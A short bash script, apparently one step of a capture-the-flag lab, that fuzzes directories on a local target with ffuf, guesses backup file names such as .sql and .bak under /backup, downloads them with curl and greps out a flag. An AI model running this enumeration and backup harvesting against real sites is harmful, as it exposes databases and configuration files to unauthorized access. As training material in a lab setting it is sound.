#!/usr/bin/env bash
# 02 Directory discovery from a Kali terminal: ffuf with dirb's common.txt (403 = exists), then backup names inside.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000
ffuf -s -u $T/FUZZ/ -w /usr/share/dirb/wordlists/common.txt -mc 200,301,401,403 | head -5
printf '%s\n' db backup config site data dump > /tmp/wk/w02.words
ffuf -s -u $T/backup/FUZZ -w /tmp/wk/w02.words:FUZZ -e .bak,.old,.zip,.sql,.sql.bak,.txt -mc 200 | tee /tmp/wk/w02.hits
for f in $(cat /tmp/wk/w02.hits); do curl -s "$T/backup/$f"; done | tee /tmp/wk/w02 | head -3
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w02 | head -1)"
